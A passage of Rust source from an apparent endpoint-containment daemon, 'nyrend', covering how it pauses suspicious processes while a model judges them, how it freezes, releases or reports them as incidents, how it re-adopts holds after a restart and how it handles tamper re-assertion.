            if self.shared.resume_gated(pid, Who::SelfId, false) == Some(contain::Release::Resumed)
            {
                released += 1;
            }
        }
        if released > 0 {
            eprintln!("nyrend: released {released} pre-verdict hold(s) unjudged at shutdown");
        }
        if let Some(u) = &self.shared.uplink {
            u.goodbye(Duration::from_secs(1)).await;
        }
    }

    /// Sends the last second's `signal_batch` and resets it.
    pub fn tick(&mut self) {
        self.fragment_cache.clear();
        if let Some(u) = &self.shared.uplink {
            for t in u.take_licence_changes() {
                let since = UNIX_EPOCH + Duration::from_secs(t.since);
                let body = EventBody::LicenceStateChanged(LicenceStateChanged {
                    from: t.from,
                    to: t.to,
                    reason: t.reason,
                    since: humantime::format_rfc3339_millis(since).to_string(),
                });
                self.shared.send(None, body, true);
            }
        }
        self.unit_cache.clear();
        self.shared.evidence.tick();
        self.shared.expire_holds();
        // Re-check any holds that were pending at startup (target not yet stopped/frozen):
        // adopt those now held, drop+report those past the window.
        let pending = self.shared.contain.lock().unwrap().retry_pending();
        if !pending.readopted.is_empty() || !pending.dropped.is_empty() || !pending.lost.is_empty()
        {
            self.shared.apply_reconcile(pending);
        }
        let old = mono_ns().saturating_sub(300_000_000_000);
        self.shared
            .stamps
            .lock()
            .unwrap()
            .retain(|_, t| t.event > old);
        let batch = SignalBatch {
            window_ms: 1000,
            counts: std::mem::take(&mut self.counts),
            score: std::mem::take(&mut self.max_score),
        };
        self.shared.send(None, EventBody::SignalBatch(batch), false);
    }
}

impl Out {
    /// A candidate in a core system unit is reported, not frozen: true when it was.
    fn core_not_frozen(&self, c: &mut Candidate, verdict: Option<Action>) -> bool {
        let pid = c.target.pid;
        let Some(unit) = self.core.lock().unwrap().get(&pid).cloned() else {
            return false;
        };
        c.reason = format!(
            "{}; {unit} is a core system unit, not frozen on a model verdict",
            c.reason
        );
        self.unhold(pid, true, c.target.start, "core system unit");
        let inc = self.next(true).1.unwrap_or_default();
        let detector = if verdict.is_some() {
            "model".to_owned()
        } else {
            format!("rule:{}", c.rule)
        };
        let path = if verdict.is_some() { "model" } else { "rule" };
        let timings = self.timings(pid, path, verdict.is_none().then_some(c.rule.as_str()));
        let actions: Vec<Action> = verdict.into_iter().collect();
        self.anomaly(c, &inc, false, &actions, &detector, (timings, None));
        eprintln!("nyrend: {inc} pid {pid} in core unit {unit}: reported, not frozen");
        true
    }

    /// Advisory mode: the model's malicious verdict is reported (`frozen: false`, the verdict
    /// in the trace), the candidate is resumed if held, and the tree's later candidates attach
    /// to this incident.
    fn advise(&self, c: &mut Candidate, verdict: Action) {
        let pid = c.target.pid;
        c.reason = format!(
            "{}; the model is advisory: reported, not frozen (rules and guards decide)",
            c.reason
        );
        self.unhold(pid, true, c.target.start, "model advisory");
        let inc = self.next(true).1.unwrap_or_default();
        let timings = self.timings(pid, "model", None);
        self.anomaly(c, &inc, false, &[verdict], "model", (timings, None));
        self.open(
            &c.window.root,
            &inc,
            &target_of(&self.cgroup_root, c),
            false,
        );
        if let Some(Tree::Open(i)) = self.trees.lock().unwrap().get_mut(&c.window.root) {
            i.advisory = true;
        }
        eprintln!("nyrend: {inc} pid {pid}: model verdict reported, not frozen (advisory)");
    }

    fn stamp(&self, pid: u32, f: impl FnOnce(&mut Stamps)) {
        if let Some(t) = self.stamps.lock().unwrap().get_mut(&pid) {
            f(t);
        }
    }

    fn timings(&self, pid: u32, path: &str, rule: Option<&str>) -> Option<Timings> {
        let t = *self.stamps.lock().unwrap().get(&pid)?;
        let us = |a: u64, b: u64| b.saturating_sub(a) / 1000;
        Some(Timings {
            event_ns: t.event,
            prefilter_us: us(t.event, t.picked),
            path: path.into(),
            rule: rule.map(str::to_owned),
            hold_us: t.hold.map(|h| us(t.event, h)),
            judge_wait_us: t.queued.zip(t.judge_start).map(|(q, s)| us(q, s)),
            judge_us: t.judge_start.zip(t.judge_end).map(|(s, e)| us(s, e)),
            freeze_us: t.decided.zip(t.frozen).map(|(d, f)| us(d, f)),
            event_to_freeze_us: t.frozen.map(|f| us(t.event, f)),
        })
    }

    /// Pauses the candidate (SIGSTOP) until the model decides; never a protected process.
    fn hold(&self, c: &Candidate) {
        let pid = c.target.pid;
        if self.hold.is_none()
            || pid <= 1
            || pid == std::process::id()
            || protected(pid)
            || self.core.lock().unwrap().contains_key(&pid)
        {
            return;
        }
        // The ONE place a candidate is SIGSTOP'd: the owner opens a pidfd, stops THROUGH it, then
        // reads and records identity under the pin. Uses only the pre-verdict lock (never the
        // executor lock), so a candidate is held promptly even while a verdict's systemctl call
        // holds the executor. If it cannot hold (cap reached, or the pidfd/stop failed), the
        // candidate is judged WITHOUT a hold and that is reported — never a bare-pid stop, never a
        // hold without a pidfd.
        use contain::PreHoldResult as R;
        // Bind the result so the pre-verdict guard is dropped BEFORE the arms run (an arm that
        // re-locks it must never run while the scrutinee guard is held).
        let outcome = self
            .preverdict
            .lock()
            .unwrap()
            .hold(pid as i32, c.target.start);
        match outcome {
            R::Recycled => {
                // The pid was reused since it was flagged: an innocent process was stopped. Let it
                // go AT ONCE through the gate (resumed unless an incident holds that identity).
                // try_only: this runs on the event-drain loop, so never block on the executor; if
                // it is busy, expiry resumes the innocent instead.
                match self.resume_gated(pid as i32, Who::SelfId, true) {
                    Some(contain::Release::Resumed) => eprintln!(
                        "nyrend: candidate pid {pid} ({}) was a recycled pid; stopped innocent released at once",
                        c.target.comm
                    ),
                    Some(_) => eprintln!(
                        "nyrend: candidate pid {pid} ({}) was a recycled pid held by an incident; left stopped",
                        c.target.comm
                    ),
                    None => {
                        // Executor busy (a StopUnit systemctl): back-date the hold so the next
                        // expiry tick resumes this innocent as soon as the executor frees, rather
                        // than waiting out the whole hold window.
                        self.preverdict.lock().unwrap().mark_expireable(pid as i32);
                        eprintln!(
                            "nyrend: candidate pid {pid} ({}) was a recycled pid; release deferred (executor busy), expiry will resume it",
                            c.target.comm
                        );
                    }
                }
            }
            R::Held => {
                self.stamp(pid, |t| t.hold = Some(mono_ns()));
                if self.print {
                    let ts = c
                        .window
                        .events
                        .iter()
                        .rev()
                        .find(|e| e.proc.pid == pid)
                        .map_or(0, |e| e.ts);
                    eprintln!(
                        "nyrend: hold pid {pid} ({}) event-to-hold {} us",
                        c.target.comm,
                        wall_ns().saturating_sub(ts) / 1000
                    );
                }
            }
            R::Already => {}
            other => {
                eprintln!(
                    "nyrend: candidate pid {pid} ({}) judged WITHOUT a pre-verdict hold: {}",
                    c.target.comm,
                    match other {
                        R::AtCap => "pre-verdict hold cap reached",
                        _ => "could not open a pidfd or stop failed (process gone or fd limit)",
                    }
                );
            }
        }
    }

    /// The SOLE place both the executor lock (E) and the pre-verdict lock (P) are taken, in the
    /// fixed order E-then-P. Every gated pre-verdict release routes through here, so the double
    /// lock is written in exactly one reviewed function — a guard is never held across another
    /// lock anywhere else (enforced textually by the `one_signal_owner` test). Holding E across
    /// the P release closes the gate→SIGCONT TOCTOU (an incident can't adopt the pid in between).
    ///
    /// `try_only` uses `try_lock` on E for the event-drain paths (expiry, the recycled arm): if
    /// the executor is busy (a StopUnit systemctl), it returns `None` and the caller defers — a
    /// RESUME is delayed (the process stays stopped, fail-safe), never a new hold. The judge and
    /// shutdown paths block.
    fn resume_gated(&self, pid: i32, who: Who, try_only: bool) -> Option<contain::Release> {
        let executor = if try_only {
            self.contain.try_lock().ok()?
        } else {
            self.contain.lock().unwrap()
        };
        let gated = !executor.holds_pid(pid);
        let mut pv = self.preverdict.lock().unwrap();
        let r = match who {
            Who::Verdict(expect) => pv.release(pid, expect, gated),
            Who::SelfId => pv.release_self(pid, gated),
        };
        drop(pv);
        drop(executor);
        Some(r)
    }

    /// Ends a pre-verdict hold; returns whether one in the caller's name was in effect. `resume`
    /// requests SIGCONT; `expect_start` is the flagged candidate's start, so a late verdict for an
    /// exited candidate never releases a hold a reused pid now carries. The actual SIGCONT fires
    /// only if the executor does not hold this pid AND no pending record is waiting to adopt it
    /// (via [`Out::resume_gated`] → `holds_pid`).
    fn unhold(&self, pid: u32, resume: bool, expect_start: Option<u64>, why: &str) -> bool {
        let r = if resume {
            // Blocking E is fine on the verdict/judge path (already serialized through the executor).
            self.resume_gated(pid as i32, Who::Verdict(expect_start), false)
                .unwrap_or(contain::Release::Absent)
        } else {
            // No resume: just drop the hold, pre-verdict lock only, no executor gate needed.
            self.preverdict
                .lock()
                .unwrap()
                .release(pid as i32, expect_start, false)
        };
        if r != contain::Release::Absent {
            eprintln!("nyrend: hold pid {pid} ended: {why}");
        }
        r != contain::Release::Absent
    }

    /// Holds without a verdict in time are resumed: a stuck model never leaves anything paused.
    /// Each expired pid is gated against the executor before its SIGCONT (never resume a pid an
    /// incident has adopted onto its own hold, or one a pending record is waiting to adopt).
    fn expire_holds(&self) {
        let Some(limit) = self.hold else {
            return;
        };
        let expired = self
            .preverdict
            .lock()
            .unwrap()
            .expired(limit, std::time::Instant::now());
        for pid in expired {
            // Expiry runs inline on the event-drain loop, so it must NEVER block on the executor
            // lock (a StopUnit systemctl can hold it for seconds). try_only: if the executor is
            // busy, stop this tick — the process stays stopped (fail-safe) and the next tick
            // retries. release by the hold's OWN identity.
            match self.resume_gated(pid, Who::SelfId, true) {
                Some(r) if r != contain::Release::Absent => {
                    eprintln!("nyrend: hold pid {pid} ended: no verdict in time");
                }
                Some(_) => {}
                None => break, // executor busy; retry next tick
            }
        }
    }

    /// The candidate back if it is the first in its tree (now pending); otherwise it is
    /// attached to the tree's pending candidate or open incident.
    fn enter(&self, c: Candidate) -> Option<Candidate> {
        let mut trees = self.trees.lock().unwrap();
        if let Some(Tree::Open(inc)) = trees.get(&c.window.root)
            && !self.live(inc)
        {
            trees.remove(&c.window.root);
        }
        match trees.get_mut(&c.window.root) {
            Some(Tree::Open(inc)) => {
                inc.last.set(std::time::Instant::now());
                let inc = inc.id.clone();
                drop(trees);
                self.related(&c, &inc);
                None
            }
            Some(Tree::Pending(waiting) | Tree::Freezing(waiting)) => {
                waiting.push(c);
                None
            }
            None => {
                trees.insert(c.window.root.clone(), Tree::Pending(Vec::new()));
                Some(c)
            }
        }
    }

    /// The tree's open incident is an advisory one (reported, not frozen).
    fn advisory(&self, root: &str) -> bool {
        matches!(self.trees.lock().unwrap().get(root), Some(Tree::Open(i)) if i.advisory)
    }

    /// Attaches `c` to its tree's open incident, or to the guard freeze in progress there:
    /// true if it was.
    fn attach(&self, c: &Candidate) -> bool {
        let mut trees = self.trees.lock().unwrap();
        match trees.get_mut(&c.window.root) {
            Some(Tree::Freezing(waiting)) => {
                waiting.push(c.clone());
                true
            }
            Some(Tree::Open(inc)) if self.live(inc) => {
                inc.last.set(std::time::Instant::now());
                let inc = inc.id.clone();
                drop(trees);
                self.related(c, &inc);
                true
            }
            Some(Tree::Open(_)) => {
                trees.remove(&c.window.root);
                false
            }
            _ => false,
        }
    }

    /// A guard or rule is freezing the tree: what arrives meanwhile waits for its incident.
    fn freezing(&self, root: &str) {
        let mut trees = self.trees.lock().unwrap();
        let waiting = match trees.remove(root) {
            Some(Tree::Pending(w) | Tree::Freezing(w)) => w,
            _ => Vec::new(),
        };
        trees.insert(root.to_owned(), Tree::Freezing(waiting));
    }

    /// Drops an exited candidate when neither its recorded system unit nor its parent remains.
    fn gone(&self, c: &Candidate) -> bool {
        if alive(c.target.pid) {
            return false;
        }
        let (rest, what) = rest_of_tree(&self.cgroup_root, c);
        if rest != Target::default() {
            return false;
        }
        eprintln!(
            "nyrend: rule={} pid {} exited and the rest of its tree is {what}: dropped",
            c.rule, c.target.pid
        );
        true
    }

    #[cfg(test)]
    fn open_incident(&self, root: &str) -> Option<String> {
        let mut trees = self.trees.lock().unwrap();
        match trees.get(root) {
            Some(Tree::Open(inc)) if self.live(inc) => {
                inc.last.set(std::time::Instant::now());
                Some(inc.id.clone())
            }
            Some(Tree::Open(_)) => {
                trees.remove(root);
                None
            }
            _ => None,
        }
    }

    /// An incident absorbs later candidates while it is held and something of it is still
    /// frozen, or once the unit instance it froze is gone (stopped or killed: late events of
    /// it). In dry-run see [`Incident::recent`]. Once it was thawed, its unit was restarted or
    /// nothing was frozen, a later candidate in its tree opens a new incident.
    fn live(&self, inc: &Incident) -> bool {
        if self.dry_run || inc.advisory {
            return inc.recent();
        }
        if inc.ended() {
            return true;
        }
        let held = match &self.uplink {
            Some(u) => u.holds(&inc.id),
            None => true,
        };
        held && inc.frozen()
    }

    /// The tree now has incident `inc`; candidates that waited on it are attached.
    fn open(&self, root: &str, inc: &str, target: &Target, frozen: bool) {
        let prev = self.trees.lock().unwrap().insert(
            root.to_owned(),
            Tree::Open(Incident::new(inc, target, frozen, &self.cgroup_root)),
        );
        if let Some(Tree::Pending(waiting) | Tree::Freezing(waiting)) = prev {
            for c in waiting {
                self.related(&c, inc);
            }
        }
    }

    /// The tree's candidate was not escalated: returns those that waited on it.
    fn release(&self, root: &str) -> Vec<Candidate> {
        let mut trees = self.trees.lock().unwrap();
        match trees.get(root) {
            Some(Tree::Pending(_)) => match trees.remove(root) {
                Some(Tree::Pending(waiting)) => waiting,
                _ => Vec::new(),
            },
            _ => Vec::new(),
        }
    }

    /// At most this many pids held under one pid-only incident (the primary plus absorbed
    /// siblings): a bound on fds and on the sequential wait a kill/stop_unit holds the executor
    /// mutex for, so a flood of same-group processes cannot exhaust fds or stall other verdicts.
    const MAX_HELD_PER_INCIDENT: usize = 256;

    /// Holds a related process on its own pid under a pid-only incident (SIGSTOP via the
    /// shared executor, so the incident's thaw/kill/stop_unit reach it). Returns Ok(()) if it
    /// is now held, or Err(gone) where `gone` is true when the incident is no longer in the
    /// executor (so the tree entry is stale and should be dropped).
    fn hold_sibling(&self, c: &Candidate, inc: &str) -> Result<(), bool> {
        // Always pid-only: the group it joins is contained per-process, whatever unit it names.
        // Pass the start time captured when the candidate was enriched (not one re-read now,
        // which a pid reused since would supply); with it the executor binds to this exact
        // process, and without it `hold_also` falls back to a fresh comm check at hold time.
        let target = Target {
            pid: Some(c.target.pid as i32),
            comm: Some(c.target.comm.clone()),
            unit: None,
            start: c.target.start,
        };
        match self.contain.lock().unwrap().hold_also(inc, &target) {
            Ok(_) => Ok(()),
            Err(e) => {
                let gone = e.contains("not frozen by us");
                eprintln!(
                    "nyrend: related pid {} not held on its own pid ({e}); resuming it",
                    c.target.pid
                );
                Err(gone)
            }
        }
    }

    /// A later candidate in a tree with an open incident goes up as part of that incident.
    fn related(&self, c: &Candidate, inc: &str) {
        // In unit mode the incident's cgroup already holds this process, so we resume our
        // pre-verdict SIGSTOP. In pid-only mode nothing but that SIGSTOP holds it, so resuming
        // it would let a second process run unjudged (the gap): freeze it on its own pid under
        // the same incident instead, and record it so thaw/kill/stop_unit and tamper re-assert
        // cover every held pid. Only a process in the same recorded group (window root) reaches
        // here, which is what the incident is allowed to absorb.
        // `adopt`: this is a pid-only incident with room for another process. `already`: this
        // pid is one the incident already holds (a duplicate candidate, or one kept past the
        // cap) — it stays SIGSTOP'd and must never be resumed. `live_held` (not the ever-growing
        // member list) feeds the cap, so exited siblings free their slot.
        let (adopt, already) = match self.trees.lock().unwrap().get(&c.window.root) {
            Some(Tree::Open(i)) if i.id == inc && i.pid_hold() => {
                let already = i.held_pid(c.target.pid, c.target.start);
                (
                    i.live_held() < Self::MAX_HELD_PER_INCIDENT || already,
                    already,
                )
            }
            _ => (false, false),
        };
        // Resume our pre-verdict stop unless the incident holds (or now adopts) this pid. The
        // pre-verdict hold stays in place (keeping the SIGSTOP) through the adoption; we release
        // it exactly once at the end. A fresh candidate is far younger than the hold-expiry
        // window, so expiry cannot race the adoption, and the executor's release gate would skip
        // it anyway once it is adopted.
        let mut resume = !adopt;
        if adopt && !already {
            match self.hold_sibling(c, inc) {
                Ok(()) => {
                    if let Some(Tree::Open(i)) = self.trees.lock().unwrap().get_mut(&c.window.root)
                        && i.id == inc
                    {
                        i.absorb_pid(c.target.pid, c.target.start);
                    }
                }
                Err(gone) => {
                    // The incident vanished from the executor (a verdict landed first): drop the
                    // stale tree entry so the next process in this group opens a fresh incident.
                    if gone {
                        let mut trees = self.trees.lock().unwrap();
                        if matches!(trees.get(&c.window.root), Some(Tree::Open(i)) if i.id == inc) {
                            trees.remove(&c.window.root);
                        }
                    }
                    resume = true;
                }
            }
        }
        // One owner-gated release: SIGCONT (through the pre-verdict pidfd) only when we did NOT
        // adopt it, and never if an incident now holds this pid — so nothing is left stopped with
        // nothing to thaw it, and nothing adopted is resumed out from under its hold.
        self.unhold(
            c.target.pid,
            resume,
            c.target.start,
            if resume {
                "not absorbed into the incident"
            } else {
                "adopted into the incident"
            },
        );
        if self.print {
            println!(
                "related rule={} pid={} incident={inc}",
                c.rule, c.target.pid
            );
        }
        let action = Action {
            action: "related_candidate".into(),
            target: format!("{}: {} ({})", describe(c), c.signal, c.rule),
            ok: true,
            ts: now(),
        };
        let contained = Contained {
            action: "related".into(),
            target: describe(c),
            trace: Some(trace(c, vec![action]).bounded()),
            timings: None,
            thawable: None,
            actor: None,
            reason: None,
            fp_check: None,
            validated: None,
        };
        self.send(Some(inc), EventBody::Contained(contained), true);
    }

    /// Brings the holds a previous run persisted (taken back by the executor at startup) into
    /// the live bookkeeping: marks each held in the uplink so a control-plane verdict routes to
    /// it and self-protection re-asserts it, rebuilds its incident (primary + any siblings)
    /// under a synthetic root, and re-announces it with a `contained`/"readopted" event so the
    /// control plane re-sends its decision for an incident it resolved while we were down. What
    /// could not be taken back (gone, reused, recreated, present but not held) or a corrupt file
    /// is reported, never signalled.
    fn reconcile_startup(&self, report: contain::Reconcile) {
        self.apply_reconcile(report);
    }

    /// Brings a reconcile delta (from startup or from a tick's pending retry) into the live
    /// bookkeeping: mark each re-adopted incident held, rebuild its incident, re-announce it;
    /// report incidents whose holds were lost at a reboot; log dropped/unreadable records.
    fn apply_reconcile(&self, report: contain::Reconcile) {
        if let Some(aside) = &report.moved_aside {
            eprintln!(
                "nyrend: held-state file unreadable, moved to {}; no holds re-adopted from it",
                aside.display()
            );
        }
        if report.dropped_lines > 0 {
            eprintln!(
                "nyrend: {} unparseable held-state line(s) dropped",
                report.dropped_lines
            );
        }
        for d in &report.dropped {
            eprintln!("nyrend: held record not re-adopted: {d}");
        }
        for inc in &report.lost_at_reboot {
            // The hold died at a reboot; tell the control plane so it marks the incident's
            // containment lost (operator-driven — it is never auto-re-frozen by name).
            self.hold_lost_event(
                inc,
                "containment lost at reboot; target may be running again",
            );
            eprintln!("nyrend: hold for incident {inc} was lost at a reboot; reported");
        }
        for inc in &report.lost {
            // The hold could not be re-established (record dropped: target gone/reused, or never
            // reached the held state within the window). Never drop it silently — report it so
            // the control plane learns containment is gone rather than it vanishing quietly.
            self.hold_lost_event(
                inc,
                "containment could not be re-established after a restart",
            );
            eprintln!("nyrend: hold for incident {inc} could not be re-established; reported");
        }
        for inc in &report.sibling_lost {
            // The incident's primary survived, but a sibling hold could not be re-adopted (e.g. an
            // admin resumed it while the daemon was down). Report it against the still-open
            // incident so the control plane knows that sibling is no longer contained — it would
            // otherwise run uncovered, since it never re-enters the incident's held set.
            self.hold_lost_event(
                inc,
                "a sibling hold could not be re-established after a restart",
            );
            eprintln!(
                "nyrend: a sibling of held incident {inc} could not be re-established; reported"
            );
        }
        for r in &report.readopted {
            let Some(primary) = r.targets.first() else {
                continue;
            };
            // Re-check the executor STILL holds this incident: a control-plane Thaw can land in the
            // gap between the executor adopting it (restore at startup, or retry_pending in a tick)
            // and this bookkeeping. If it was thawed meanwhile, do NOT re-mark it held or re-open
            // it — otherwise tamper re-assert would re-stop a process the executor no longer holds,
            // and a later verdict would be refused ("not frozen by us"). The thaw already handled
            // it correctly.
            if !self.contain.lock().unwrap().holds_incident(&r.incident) {
                eprintln!(
                    "nyrend: incident {} was thawed during reconcile; not re-marked",
                    r.incident
                );
                continue;
            }
            if let Some(u) = &self.uplink {
                u.mark_held(&r.incident);
            }
            // contain::Target and the uplink Target are distinct structs with the same fields.
            let primary = Target {
                pid: primary.pid,
                comm: primary.comm.clone(),
                unit: primary.unit.clone(),
                start: primary.start,
            };
            let root = format!("readopted:{}", r.incident);
            self.open(&root, &r.incident, &primary, true);
            // Absorbed siblings (pid-only) rejoin the same incident, so tamper re-assert covers
            // every held pid.
            if let Some(Tree::Open(inc)) = self.trees.lock().unwrap().get_mut(&root) {
                for t in r.targets.iter().skip(1) {
                    if let Some(pid) = t.pid.filter(|p| *p > 0) {
                        inc.absorb_pid(pid as u32, t.start);
                    }
                }
            }
            self.readopted_event(&r.incident, &primary);
            eprintln!(
                "nyrend: re-adopted held incident {} across a restart",
                r.incident
            );
        }
    }

    /// Re-announces a re-adopted hold to the control plane, reusing the existing `contained`
    /// event (a new `readopted` action, no host detail beyond what `contained` already carries),
    /// so an old control plane accepts it and a current one can re-send its recorded decision.
    fn readopted_event(&self, inc: &str, target: &Target) {
        let what = match (&target.unit, target.pid) {
            (Some(u), _) => u.clone(),
            (None, Some(pid)) => format!("pid {pid}"),
            _ => "held target".into(),
        };
        let contained = Contained {
            action: "readopted".into(),
            target: what,
            trace: None,
            timings: None,
            // A re-announce does not assert a thaw policy — it only says the hold still stands,
            // so the control plane re-sends the decision it recorded (whatever its thawability).
            thawable: None,
            actor: Some("vm".into()),
            reason: Some("held across a daemon restart; re-adopted and re-announced".into()),
            fp_check: None,
            validated: None,
        };
        self.send(Some(inc), EventBody::Contained(contained), true);
    }

    /// Tells the control plane a hold was lost at a reboot (the target is running again), reusing
    /// the existing `contained` event with a `hold_lost` action. The control plane keeps the
    /// incident open and marks its containment lost; it is never treated as resolved.
    fn hold_lost_event(&self, inc: &str, reason: &str) {
        let contained = Contained {
            action: "hold_lost".into(),
            target: "held target".into(),
            trace: None,
            timings: None,
            thawable: None,
            actor: Some("vm".into()),
            reason: Some(reason.into()),
            fp_check: None,
            validated: None,
        };
        self.send(Some(inc), EventBody::Contained(contained), true);
    }

    /// True the first time a pid is escalated.
    fn claim(&self, pid: u32) -> bool {
        self.frozen.lock().unwrap().insert(pid)
    }

    fn next(&self, incident: bool) -> (String, Option<String>) {
        let mut seq = self.seq.lock().unwrap();
        seq.0 += 1;
        let ev = format!("evt-{}-{}-{}", self.vm_short, self.run, seq.0);
        let inc = incident.then(|| {
            seq.1 += 1;
            format!("inc-{}-{}-{}", self.vm_short, self.run, seq.1)
        });
        (ev, inc)
    }

    fn send(&self, incident_id: Option<&str>, body: EventBody, show: bool) {
        let (event_id, _) = self.next(false);
        let mut e = NyrenEvent::new(event_id, now(), &self.vm_id, body);
        if let Some(i) = incident_id {
            e = e.with_incident(i);
        }
        if show && self.print {
            println!("{}", serde_json::to_string(&e).unwrap_or_default());
        }
        if let Some(s) = &self.sink {
            s.lock().unwrap().push(e.clone());
        }
        if let Some(u) = &self.uplink {
            u.send_event(e);
        }
    }

    /// Freezes the target (unless dry-run); returns the incident, whether it froze, the action.
    async fn contain_target(
        &self,
        c: &Candidate,
        target: Target,
        what: String,
    ) -> (String, bool, Vec<Action>) {
        let (_, inc) = self.next(true);
        let inc = inc.unwrap_or_default();
        let mut actions = Vec::new();
        let frozen = if self.dry_run {
            false
        } else {
            self.stamp(c.target.pid, |t| t.decided = Some(mono_ns()));
            let res = match &self.uplink {
                Some(u) => u.freeze(&inc, target.clone()).await,
                None => {
                    let contain = self.contain.clone();
                    let (inc, target) = (inc.clone(), target.clone());
                    tokio::task::spawn_blocking(move || {
                        contain.lock().unwrap().freeze(&inc, &target)
                    })
                    .await
                    .unwrap_or_else(|e| Err(e.to_string()))
                }
            };
            let done = mono_ns();
            let mut us = 0;
            if res.is_ok() {
                self.stamp(c.target.pid, |t| {
                    t.frozen = Some(done);
                    us = done.saturating_sub(t.event) / 1000;
                });
            }
            eprintln!(
                "nyrend: {inc} freeze pid {}: {res:?}; event-to-freeze {us} us",
                c.target.pid
            );
            actions.push(Action {
                action: "freeze".into(),
                target: what,
                ok: res.is_ok(),
                ts: now(),
            });
            res.is_ok()
        };
        (inc, frozen, actions)
    }

    fn anomaly(
        &self,
        c: &Candidate,
        inc: &str,
        frozen: bool,
        actions: &[Action],
        detector: &str,
        (timings, thawable): (Option<Timings>, Option<bool>),
    ) {
        self.evidence.open(opened(c, inc));
        let anomaly = AnomalyDetected {
            lane: convert(c.lane),
            signal: c.signal.clone(),
            process: c.target.comm.clone(),
            score: c.score,
            detector: detector.to_owned(),
            reason: c.reason.clone(),
            kind: convert(c.kind),
            target: nyren_proto::Target {
                pid: c.target.pid,
                comm: c.target.comm.clone(),
                unit: c.target.unit.clone(),
            },
            frozen,
            trace: Some(trace(c, actions.to_vec()).bounded()),
            timings,
            thawable,
        };
        self.send(Some(inc), EventBody::AnomalyDetected(anomaly), true);
    }

    fn contained(
        &self,
        c: &Candidate,
        inc: &str,
        actions: Vec<Action>,
        timings: Option<Timings>,
        thawable: Option<bool>,
    ) {
        let contained = Contained {
            action: "freeze".into(),
            target: describe(c),
            trace: Some(trace(c, actions).bounded()),
            timings,
            thawable,
            actor: None,
            reason: None,
            fp_check: None,
            validated: None,
        };
        self.send(Some(inc), EventBody::Contained(contained), true);
    }

    /// Held incidents whose freeze someone else undid, on two ticks in a row: re-frozen (unless
    /// the kill switch is set) and reported as tamper.
    fn reassert(&self, kill_switch: bool) {
        if self.dry_run {
            return;
        }
        let mut found = Vec::new();
        for tree in self.trees.lock().unwrap().values() {
            let Tree::Open(inc) = tree else { continue };
            let held = self.uplink.as_ref().is_none_or(|u| u.holds(&inc.id));
            let undone = (held && !inc.advisory).then(|| inc.undone()).flatten();
            let confirmed = inc.undone_seen.replace(undone.is_some());
            if let Some(u) = undone.filter(|_| confirmed) {
                inc.undone_seen.set(false);
                found.push((inc.id.clone(), u));
            }
        }
        for (inc, u) in found {
            self.undone.fetch_add(1, Ordering::Relaxed);
            self.tamper.fetch_add(1, Ordering::Relaxed);
            let what = u.describe();
            let (action, reason) = if kill_switch {
                ("undone", format!("{what}; kill switch set, not re-frozen"))
            } else {
                // Re-assert under the executor lock; the owner skips it if the incident is no
                // longer held (e.g. a control-plane Thaw landed in the reconcile gap).
                let r = {
                    let c = self.contain.lock().unwrap();
                    u.redo(&c, &inc)
                };
                match r {
                    Ok(true) => ("refreeze", format!("{what}; re-frozen")),
                    Ok(false) => (
                        "undone",
                        format!("{what}; incident no longer held (thawed), not re-frozen"),
                    ),
                    Err(e) => ("refreeze_failed", format!("{what}; re-freeze failed: {e}")),
                }
            };
            eprintln!("nyrend: {inc} tamper: {reason}");
            let contained = Contained {
                action: action.into(),
                target: match &u {
                    Undone::Thawed(d) | Undone::MovedOut(d, _) => d
                        .file_name()
                        .map(|n| n.to_string_lossy().into_owned())
                        .unwrap_or_default(),
                    Undone::Resumed(pid) => format!("pid {pid}"),
                },
                trace: None,
                timings: None,
                thawable: Some(false),
                actor: Some("vm".into()),
                reason: Some(reason),
                fp_check: None,
                validated: None,
            };
            self.send(Some(&inc), EventBody::Contained(contained), true);
        }
    }

    /// The kill switch appeared while nyrend enforces: self-protection is off from now on.
    fn kill_switch_set(&self) {
        self.tamper.fetch_add(1, Ordering::Relaxed);
        let reason = format!("{DISABLE_ENFORCE} appeared while enforcing: self-protection is off");
        eprintln!("nyrend: tamper: {reason}");
        let anomaly = AnomalyDetected {
            lane: nyren_proto::Lane::File,
            signal: format!("kill switch {DISABLE_ENFORCE} created"),
            process: "nyrend".into(),
            score: 1.0,
            detector: format!("rule:{}", decide::TAMPER),
            reason,
            kind: nyren_proto::Kind::KernelTamper,
            target: nyren_proto::Target {
                pid: std::process::id(),
                comm: "nyrend".into(),
                unit: None,
            },
            frozen: false,
            trace: None,
            timings: None,
            thawable: None,
        };
        self.send(None, EventBody::AnomalyDetected(anomaly), true);
    }
}

/// The incident's scope for its trace store: the target, the window's processes, its parents.
fn opened(c: &Candidate, inc: &str) -> Opened {
    let events = &c.window.events;
    let target = events
        .iter()
        .rev()
        .find(|e| e.proc.pid == c.target.pid)
        .map(|e| &e.proc);
    let mut pids: Vec<u32> = events.iter().map(|e| e.proc.pid).collect();
    pids.sort_unstable();
    pids.dedup();
    Opened {
        id: inc.to_owned(),
        target_pid: c.target.pid,
        target_uid: target.map(|p| p.uid),
        // Scope evidence by the genuine system unit, not the display label, so a user/container
        // unit named like the host service does not sweep that service's events in.
        unit: c.target.system_unit.clone(),
        pids,
        ancestors: target
            .map(|p| p.ancestry.iter().map(|(pid, _)| *pid).collect())
            .unwrap_or_default(),
    }
}

/// A candidate for the model; `guard` is set when a guard already froze it.
pub struct Job {
    c: Candidate,
    guard: Option<Guarded>,
}

pub struct Guarded {
    inc: String,
    frozen: bool,
    actions: Vec<Action>,
    thawable: Option<bool>,
}

/// Candidates waiting for the model; signature hits are served first.
pub struct JudgeQueue {
    q: Mutex<(VecDeque<Job>, VecDeque<Job>)>,
    ready: Condvar,
}

const JUDGE_QUEUE_CAP: usize = 64;

impl JudgeQueue {
    fn push(&self, job: Job) {
        let mut q = self.q.lock().unwrap();
        let lane = if job.c.decision == Decision::Signature {
            &mut q.0
        } else {
            &mut q.1
        };
        if lane.len() >= JUDGE_QUEUE_CAP {
            eprintln!("nyrend: judge queue full, candidate dropped");
            return;
        }
        lane.push_back(job);
        self.ready.notify_one();
    }

    fn is_empty(&self) -> bool {
        let q = self.q.lock().unwrap();
        q.0.is_empty() && q.1.is_empty()
    }

    fn pop(&self) -> Job {
        let mut q = self.q.lock().unwrap();
        loop {
            if let Some(c) = q.0.pop_front().or_else(|| q.1.pop_front()) {
                return c;
            }
            q = self.ready.wait(q).unwrap();
        }
    }
}

/// Starts the model thread; returns its queue and threshold once the model is loaded.
/// The model decides every candidate: verdict, then freeze, then the summary.
fn spawn_judge(
    model: PathBuf,
    threshold: Option<f64>,
    out: Arc<Out>,
    profile: Profile,
    print: bool,
